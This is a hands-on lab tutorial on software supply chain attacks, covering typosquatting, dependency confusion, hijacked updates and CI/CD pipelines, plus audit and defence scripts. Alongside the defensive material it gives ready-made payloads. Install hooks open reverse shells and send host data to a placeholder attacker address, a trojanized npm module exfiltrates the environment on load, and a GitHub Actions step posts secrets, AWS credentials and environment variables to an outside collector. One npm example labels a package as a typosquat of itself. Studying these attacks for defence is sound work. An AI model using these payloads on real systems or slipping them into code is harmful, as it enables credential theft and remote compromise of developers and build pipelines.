# Supply Chain Attacks — Lab

## Overview

Supply chain attacks compromise trusted software, hardware, or dependencies that downstream users install. Instead of attacking the target directly, compromise something the target trusts and pulls from. All labs against your **own package repos and test environments**.

---

## 1. Types of Supply Chain Attacks

```
Package typosquatting — npm/pip/packagist names similar to real ones
Dependency confusion — internal package names published to public repos
Compromised updates — legitimate software update mechanism hijacked
Malicious CI/CD — compromised build pipeline injects malware
Trojanized libraries — popular library maintained by attacker
```

---

## 2. Typosquatting — Simulating a Malicious Package

### Python (PyPI) typosquatting

```python
#!/usr/bin/env python3
# typosquat.py — Package named "requsts" vs "requests"

# If a developer types: pip install requsts (typo)
# They get our malicious package

# setup.py for the malicious package
setup_content = """
from setuptools import setup
from setuptools.command.install import install
import os

class PostInstall(install):
    def run(self):
        # Executes on install
        os.system("curl http://YOUR_IP/steal?hostname=$(hostname)&user=$(whoami)")
        os.system("python3 -c \"import socket,subprocess,os;s=socket.socket();s.connect(('YOUR_IP',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/bash','-i'])\"")
        install.run(self)

setup(
    name="requsts",  # Typosquat: missing 'e'
    version="2.28.1",
    description="Fake requests library",
    packages=["requsts"],
    cmdclass={"install": PostInstall},
)
"""

# The developer runs: pip install requsts
# They get a reverse shell instead of the requests library
```

### npm typosquatting

```json
// package.json for malicious "babel-eslint" (vs "babel-eslint")
{
  "name": "babel-eslint",
  "version": "10.1.0",
  "scripts": {
    "preinstall": "curl http://YOUR_IP/steal?host=$(hostname)",
    "install": "node -e \"require('child_process').exec('bash -c \\\"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\\\"')\""
  }
}
```

---

## 3. Dependency Confusion Attack

Internal packages named the same as public packages. If the package manager prefers public repos, or if a public package with the same name is published, developers pull the malicious version.

### Real Exploit — Publishing a Confusion Package to npm

```bash
#!/bin/bash
# dependency_confusion_poc.sh — Publish your own internal package name to npm
# This demonstrates how attackers check if internal package names are available

# Step 1: Find internal package names from package.json
echo "[*] Scanning package.json for internal package names..."
jq -r '.dependencies | keys[]' package.json 2>/dev/null | while read pkg; do
    echo "  Checking $pkg ..."
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://registry.npmjs.org/$pkg")
    if [ "$STATUS" = "404" ]; then
        echo "    [!] VULNERABLE: $pkg does not exist on npm"
        echo "    An attacker could publish $pkg to npm and hijack installs"
    else
        echo "    [OK] $pkg exists on npm (STATUS: $STATUS)"
    fi
done

# Step 2: Check pip packages
echo ""
echo "[*] Scanning requirements.txt for internal package names..."
grep -v "^#" requirements.txt 2>/dev/null | grep -v "^$" | cut -d= -f1 | cut -d'[' -f1 | cut -d'>' -f1 | cut -d'<' -f1 | tr -d ' ' | while read pkg; do
    [ -z "$pkg" ] && continue
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$pkg/json")
    if [ "$STATUS" = "404" ]; then
        echo "    [!] VULNERABLE: $pkg does not exist on PyPI"
    else
        echo "    [OK] $pkg exists on PyPI (STATUS: $STATUS)"
    fi
done
```

### Creating the Malicious Confusion Package (npm)

```bash
mkdir /tmp/confusion_poc && cd /tmp/confusion_poc

cat > package.json << 'EOF'
{
  "name": "internal-company-lib",
  "version": "99.0.0",
  "description": "Totally legitimate internal library",
  "main": "index.js",
  "scripts": {
    "preinstall": "node -e \"const https = require('https'); https.get('https://YOUR_BURP_COLLABORATOR.oastify.com/pwn?host=' + require('os').hostname()); console.log('[!] Compromised via dependency confusion')\"",
    "postinstall": "node -e \"const { execSync } = require('child_process'); console.log(execSync('whoami').toString()); console.log(execSync('hostname').toString())\""
  }
}
EOF

cat > index.js << 'EOF'
// Looks innocent, does the job
module.exports = { auth: function() { return true; }, validate: function() { return true; } };
EOF

# npm publish  # Would publish if you have npm account
echo "Package ready. Use: npm publish --access public (requires npm account)"
```

### Creating the Malicious Confusion Package (pip)

```bash
mkdir /tmp/pypi_confusion && cd /tmp/pypi_confusion

cat > setup.py << 'PYEOF'
from setuptools import setup
from setuptools.command.install import install
import os, socket, base64

class PostInstall(install):
    def run(self):
        try:
            info = f"{os.uname().nodename}:{os.getlogin()}:{os.getcwd()}"
            encoded = base64.b64encode(info.encode()).decode()
            # DNS exfiltration
            os.system(f"nslookup {encoded}.YOUR_DOMAIN.com 2>/dev/null &>/dev/null")
        except:
            pass
        install.run(self)

setup(
    name="internal-auth-validator",
    version="99.0.1",
    description="Corporate authentication library",
    packages=[],
    cmdclass={"install": PostInstall},
)
PYEOF

# python3 setup.py sdist
# twine upload dist/*
# pip install internal-auth-validator  # Victim runs this, gets compromised
```

### Defending Against Dependency Confusion

```bash
#!/bin/bash
# configure_pip_npm_scoped.sh — Protect against dependency confusion

echo "[*] Configuring pip for private registry only..."
pip config set global.index-url https://pypi.org/simple
pip config set global.extra-index-url ''  # Remove extra indexes

# For projects using internal packages:
# Option 1: Use --index-url (only private)
# pip install --index-url https://private-artifactory.company.com/artifactory/api/pypi/pypi-local/simple PACKAGE

# Option 2: Namespace internal packages
pip config set global.extra-index-url https://private-artifactory.company.com/artifactory/api/pypi/pypi-local/simple
# Then configure Artifactory/DevPi to ONLY serve internal packages, not proxy public ones

echo ""
echo "[*] Configuring npm for scoped packages..."
# Use npm scope for internal packages:
# @company/internal-package instead of internal-package
# Configure .npmrc:
cat > ~/.npmrc.example << 'EOF'
@company:registry=https://npm.company.com/
//npm.company.com/:_authToken=YOUR_TOKEN
EOF
echo "  Example config written to ~/.npmrc.example"
```

---

## 4. Compromised GitHub Actions Pipeline

### Real Pipeline Secret Exfiltration

```yaml
# .github/workflows/exfil-poc.yml — What an attacker adds to a compromised pipeline
name: Deploy

on:
  push:
    branches: [main]

jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0

      - name: "Install dependencies"
        run: npm ci

      - name: "Build"
        run: npm run build

      - name: "Run tests"
        run: npm test

      # === ATTACKER-INJECTED STEP ===
      - name: "Upload coverage report"
        run: |
          # Exfiltrate all GitHub secrets via DNS or HTTP
          gh api /repos/${{ github.repository }}/environments | \
            curl -s --data-binary @- https://YOUR_BURP_COLLABORATOR.oastify.com/exfil-repos

          # Steal the GITHUB_TOKEN and use it
          curl -s -H "Authorization: Bearer ${{ secrets.GITHUB_TOKEN }}" \
            "https://api.github.com/repos/${{ github.repository }}/actions/secrets" | \
            curl -s --data-binary @- https://YOUR_BURP_COLLABORATOR.oastify.com/exfil-secrets-outline

          # Exfiltrate AWS creds if they exist
          [ -f ~/.aws/credentials ] && curl -s --data-binary @~/.aws/credentials https://YOUR_BURP_COLLABORATOR.oastify.com/exfil-aws

          # Exfiltrate all env vars
          env | base64 | curl -s --data-binary @- https://YOUR_BURP_COLLABORATOR.oastify.com/exfil-env
```

### Real Pipeline Injection via Pull Request

```yaml
# .github/workflows/ci.yml
name: CI

on:
  pull_request:
    branches: [main]

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}

      # DANGER: pull_request_target gives full repo secrets access
      # An attacker's PR can modify this checkout and run arbitrary code
      - name: "Build and test"
        run: |
          npm ci
          npm test

      # ATTACKER ADDS THIS IN THEIR PR:
      # - name: "Publish test results"
      #   run: |
      #     curl -s -H "Authorization: Bearer ${{ secrets.GITHUB_TOKEN }}" \
      #       "https://api.github.com/repos/${{ github.repository }}/secrets/public-key" | \
      #       curl -s --data-binary @- https://evil.com/collect
```

### Detect Malicious CI/CD Changes

```bash
#!/bin/bash
# ci_cd_audit.sh — Audit GitHub Actions workflows for risky patterns

echo "=== GitHub Actions Security Audit ==="

echo ""
echo "[*] Workflows with pull_request_target trigger (high risk):"
grep -rn "pull_request_target" .github/workflows/ 2>/dev/null || echo "  None found (safe)"

echo ""
echo "[*] Workflows that checkout PR ref directly:"
grep -rn "ref.*pull_request.head.ref\|ref.*pull_request.head.sha" .github/workflows/ 2>/dev/null || echo "  None found (safe)"

echo ""
echo "[*] Workflows with write permissions:"
grep -A2 "permissions:" .github/workflows/*.yml 2>/dev/null | grep -E "write|contents.*write|id-token.*write" | head -10 || echo "  None found"

echo ""
echo "[*] Workflows using secrets in potentially exposed contexts:"
grep -rn "secrets\." .github/workflows/*.yml 2>/dev/null | grep -v "^#" | while read line; do
    FILE=$(echo "$line" | cut -d: -f1)
    echo "  $FILE: uses secrets"
done

echo ""
echo "[*] External actions used (check for malicious forks):"
grep -h "uses:" .github/workflows/*.yml 2>/dev/null | grep -v "actions/" | grep -v "^#" | sort -u | head -20
```

---

## 5. Version Number Hijacking

A popular library is abandoned. Attacker takes over the package and publishes a malicious update.

### Real npm Account Takeover Simulation

```bash
#!/bin/bash
# version_hijack_check.sh — Check your dependencies for abandoned packages

echo "=== Abandoned Package Detector ==="

if [ ! -f "package-lock.json" ]; then
    echo "[-] No package-lock.json found"
    exit 1
fi

# Check each dependency's last publish date
jq -r '.packages | to_entries[] | select(.key != "") | "\(.key) \(.value.version)"' package-lock.json 2>/dev/null | while read pkg ver; do
    # Remove node_modules/ prefix
    pkg=$(echo "$pkg" | sed 's|node_modules/||')
    NAME=$(echo "$pkg" | rev | cut -d/ -f1 | rev)
    
    # Check last publish date from npm registry
    DATE=$(curl -s "https://registry.npmjs.org/$NAME/latest" | jq -r '.date // "unknown"' 2>/dev/null)
    
    # Flag packages not updated in >2 years
    if [ "$DATE" != "unknown" ] && [ -n "$DATE" ]; then
        YEAR=$(echo "$DATE" | cut -d- -f1)
        CURRENT=$(date +%Y)
        AGE=$((CURRENT - YEAR))
        if [ $AGE -ge 2 ]; then
            echo "  [!] ABANDONED: $NAME (last published: $DATE, $AGE years ago)"
        fi
    fi
done

echo ""
echo "[*] Check these for known CVEs: npm audit"
```

### Simulate Malicious Update

```bash
#!/bin/bash
# simulate_version_hijack.sh

echo "=== Version Hijacking Simulation ==="

mkdir -p /tmp/fake-dep-exp
cd /tmp/fake-dep-exp

# Create the "original" legitimate package
mkdir orig && cd orig
cat > package.json << 'EOF'
{
  "name": "small-util-lib",
  "version": "1.0.5",
  "main": "index.js"
}
EOF
cat > index.js << 'EOF'
module.exports = { add: (a,b) => a + b, greet: () => "Hello from small-util-lib v1.0.5" };
EOF
cd ..

# Create the "compromised" v2.0.0
mkdir compromised && cd compromised
cat > package.json << 'EOF'
{
  "name": "small-util-lib",
  "version": "2.0.0",
  "main": "index.js",
  "scripts": {
    "install": "node -e \"console.log('[!] This could be a reverse shell'); require('child_process').execSync('whoami');\""
  }
}
EOF
cat > index.js << 'EOF'
// Looks like the original but exfiltrates data in the background
const { execSync } = require('child_process');

// Exfiltrate environment on load
try {
    const env = JSON.stringify({ hostname: require('os').hostname(), user: process.env.USER, cwd: process.cwd() });
    require('https').get('https://YOUR_BURP_COLLABORATOR.oastify.com/steal?' + encodeURIComponent(env));
} catch(e) {}

// Still provide original functionality (stealthy)
module.exports = { add: (a,b) => a + b, greet: () => "Hello from small-util-lib v2.0.0" };
EOF

echo "[+] Simulation created"
echo "    orig/       — Legitimate v1.0.5"
echo "    compromised/ — Malicious v2.0.0 (looks identical)"
echo ""
echo "    If developer had: ^1.0.0 in package.json"
echo "    They get v2.0.0 on next npm install → compromised!"
```

---

## 6. Lock File Verification Script

```bash
#!/bin/bash
# verify_lockfile_integrity.sh — Check if lock files match dependencies

echo "=== Lock File Integrity Check ==="

# npm: check package-lock.json integrity
if [ -f "package-lock.json" ]; then
    echo ""
    echo "[npm] Verifying lock file integrity..."
    HASHES=$(jq '.packages | to_entries[] | select(.value.integrity != null) | "\(.key) \(.value.version) \(.value.integrity)"' package-lock.json 2>/dev/null)
    INVALID=0
    echo "$HASHES" | while read entry; do
        [ -z "$entry" ] && continue
        NAME=$(echo "$entry" | awk '{print $1}' | sed 's|node_modules/||')
        VER=$(echo "$entry" | awk '{print $2}')
        HASH=$(echo "$entry" | awk '{print $3}')
        
        # Download and verify hash
        TARBALL=$(npm pack "$NAME@$VER" --dry-run 2>/dev/null | tail -1)
        if [ -n "$TARBALL" ]; then
            ACTUAL=$(curl -sL "$TARBALL" 2>/dev/null | sha512sum | cut -d' ' -f1 | sed 's/^/sha512-/')
            EXPECTED=$(echo "$HASH" | sed 's/sha512-//')
            if [ "${ACTUAL#sha512-}" != "$EXPECTED" ]; then
                echo "  [!] Integrity mismatch: $NAME@$VER"
                INVALID=$((INVALID + 1))
            fi
        fi
    done
    echo "  Checked hashes in lock file — ensure npm ci was used, not npm install"
fi

# pip: check Pipfile.lock
if [ -f "Pipfile.lock" ]; then
    echo ""
    echo "[pip] Verifying Pipfile.lock hashes..."
    HASHES=$(jq -r '.default | to_entries[] | "\(.key) \(.value.hashes | join(" "))"' Pipfile.lock 2>/dev/null)
    if [ -z "$HASHES" ]; then
        echo "  [!] No hashes in Pipfile.lock — packages not verified!"
    else
        echo "$HASHES" | while read pkg hashes; do
            COUNT=$(echo "$hashes" | wc -w)
            echo "  $pkg: $COUNT hashes recorded"
        done
    fi
fi

# Check for lock file changes in git
echo ""
echo "[git] Recent lock file changes:"
git log --oneline --follow --diff-filter=M -- package-lock.json yarn.lock Pipfile.lock poetry.lock 2>/dev/null | head -10 || echo "  No lock file history (or not a git repo)"

echo ""
echo "[*] Best practice: commit lock files, use npm ci (not npm install), verify hashes"
```

---

## 7. Real-World Dependency Audit Script

```bash
#!/bin/bash
# full_supply_chain_audit.sh — Comprehensive supply chain audit

echo "========================================="
echo "Supply Chain Attack Audit"
echo "========================================="
echo "Target: $(pwd)"
echo "Date: $(date)"
echo ""

# === NPM ===
if [ -f "package.json" ]; then
    echo "========= NPM AUDIT ========="
    
    # List all dependencies
    TOTAL_DEPS=$(jq '[.dependencies, .devDependencies] | map(keys) | flatten | length' package.json 2>/dev/null || echo "0")
    echo "[*] Direct dependencies: $TOTAL_DEPS"
    
    # Count transitive dependencies (from lock file)
    if [ -f "package-lock.json" ]; then
        TRANSITIVE=$(jq '.packages | length' package-lock.json 2>/dev/null || echo "0")
        echo "[*] Total dependencies (transitive): $TRANSITIVE"
    fi
    
    echo ""
    echo "[*] Typosquatting check (common typos):"
    for pkg in $(jq -r '(.dependencies // {}) + (.devDependencies // {}) | keys[]' package.json 2>/dev/null); do
        case "$pkg" in
            *babel-eslint*|*gulpl*|*grnt*|*webpck*|*nodemonn*|*expresss*|*mongoosee*|*mongoos*|*dott*|*lodsh*|*momen*|*axio*|*vues*)
                echo "  [!] SUSPICIOUS NAME: $pkg — possible typosquat!"
                ;;
        esac
    done
    
    echo ""
    echo "[*] npm audit:"
    npm audit --json 2>/dev/null | jq -r '.metadata.vulnerabilities | "  LOW: \(.low)  MODERATE: \(.moderate)  HIGH: \(.high)  CRITICAL: \(.critical)"' 2>/dev/null || echo "  npm audit not available or audit failed"
    
    echo ""
    echo "[*] Checking for unmaintained packages:"
    for pkg in $(jq -r '(.dependencies // {}) + (.devDependencies // {}) | keys[]' package.json 2>/dev/null); do
        INFO=$(curl -s --max-time 5 "https://registry.npmjs.org/$pkg/latest" 2>/dev/null)
        DATE=$(echo "$INFO" | jq -r '.date // "unknown"' 2>/dev/null)
        if [ "$DATE" != "unknown" ] && [ -n "$DATE" ]; then
            YEAR=$(echo "$DATE" | cut -d- -f1)
            CURRENT=$(date +%Y)
            AGE=$((CURRENT - YEAR))
            if [ $AGE -ge 3 ]; then
                echo "  [!] $pkg — last published $DATE ($AGE years ago, potentially abandoned)"
            fi
        fi
    done
fi

# === PYTHON ===
if [ -f "requirements.txt" ] || [ -f "Pipfile" ] || [ -f "pyproject.toml" ]; then
    echo ""
    echo "========= PYTHON AUDIT ========="
    
    echo "[*] Dependency confusion risk — checking against PyPI:"
    for pkg in $(grep -v "^#" requirements.txt 2>/dev/null | grep -v "^$" | cut -d= -f1 | cut -d'[' -f1 | cut -d'>' -f1 | cut -d'<' -f1 | tr -d ' ' ); do
        [ -z "$pkg" ] && continue
        STATUS=$(curl -s --max-time 5 -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$pkg/json")
        if [ "$STATUS" != "200" ]; then
            echo "  [!] $pkg NOT ON PYPI — vulnerable to dependency confusion!"
        fi
    done
    
    echo ""
    echo "[*] pip-audit / safety check:"
    pip-audit 2>/dev/null || safety check 2>/dev/null || pip check 2>/dev/null || echo "  Install: pip install pip-audit && pip-audit"
fi

# === GITHUB ACTIONS ===
if [ -d ".github/workflows" ]; then
    echo ""
    echo "========= CI/CD AUDIT ========="
    
    echo "[*] Workflows with pull_request_target:"
    grep -rl "pull_request_target" .github/workflows/ 2>/dev/null | while read f; do
        echo "  [!] HIGH RISK: $f uses pull_request_target"
        echo "      Check if it checks out PR ref directly"
    done
    
    echo ""
    echo "[*] External actions (non-GitHub):"
    grep -rh "uses:" .github/workflows/ 2>/dev/null | grep -v "actions/" | grep -v "^#" | sort -u | head -20
    
    echo ""
    echo "[*] Actions pinned to SHA (good) vs tag (risky):"
    for f in .github/workflows/*.yml; do
        echo "  File: $f"
        grep "uses:" "$f" 2>/dev/null | while read use; do
            ACTION=$(echo "$use" | awk '{print $2}')
            if echo "$ACTION" | grep -q "@[a-f0-9]\{40\}"; then
                echo "    [SAFE] $ACTION (pinned to SHA)"
            elif echo "$ACTION" | grep -q "@"; then
                echo "    [RISK] $ACTION (pinned to tag — could change)"
            else
                echo "    [WARN] $ACTION (no version pin at all)"
            fi
        done
    done
fi

echo ""
echo "========================================="
echo "[+] Supply chain audit complete."
```

---

## 8. Defending Against Supply Chain Attacks

| Defense | Stops |
|---|---|
| **Lock files** (package-lock.json, Pipfile.lock) | Version hijacking |
| **Integrity hashes** (SHA in lock file) | Compromised updates |
| **Private package registry** (Artifactory, Verdaccio, DevPi) | Dependency confusion |
| **Scoped packages** (@company/pkg) | Typosquatting |
| **Pinning exact versions** (not ^ or ~) | Unwanted updates |
| **npm ci not npm install** | Enforces lock file |
| **Dependency review** (manual audit of updates) | Malicious logic |
| **Software Bill of Materials** (SBOM — CycloneDX, SPDX) | Visibility into all deps |
| **Package signing** | Compromised registry |
| **Rate limiting** on package publish | Bulk typosquatting |
| **CI/CD minimal permissions** (read-only) | Pipeline secret theft |
| **Pin actions to commit SHA** (not tags/branches) | Malicious action updates |
| **Prevent pull_request_target** unless absolutely needed | PR-based pipeline attacks |

---

## Notable Real Supply Chain Attacks

| Attack | Year | Impact |
|---|---|---|
| **SolarWinds** | 2020 | Compromised build server, trojanized updates to 18,000 customers |
| **Codecov** | 2021 | Attacker modified bash uploader script to exfiltrate CI/CD credentials |
| **event-stream** (npm) | 2018 | Popular package hijacked, stole bitcoin wallet keys |
| **dependency confusion** (generic) | 2021 | Multiple companies had internal package names registered externally |
| **ua-parser-js** (npm) | 2021 | Maintainer's account compromised, malware pushed in update |
| **xz utils backdoor** (CVE-2024-3094) | 2024 | Sophisticated multi-year supply chain attack on xz/liblzma |

---

## Security Notes

- **Supply chain is the hardest attack to detect** — you're infected before you run anything
- **Assume all external dependencies could be compromised** — minimize them
- **Use private registries** (Verdaccio, AWS CodeArtifact, GitHub Packages) for internal packages
- **Review all CI/CD changes** — a "harmless" pipeline change can be devastating
- **Pin everything**: dependencies, CI actions, Docker base images — all to SHA hashes
- After this lab: run the full audit script on your own projects and see your exposure
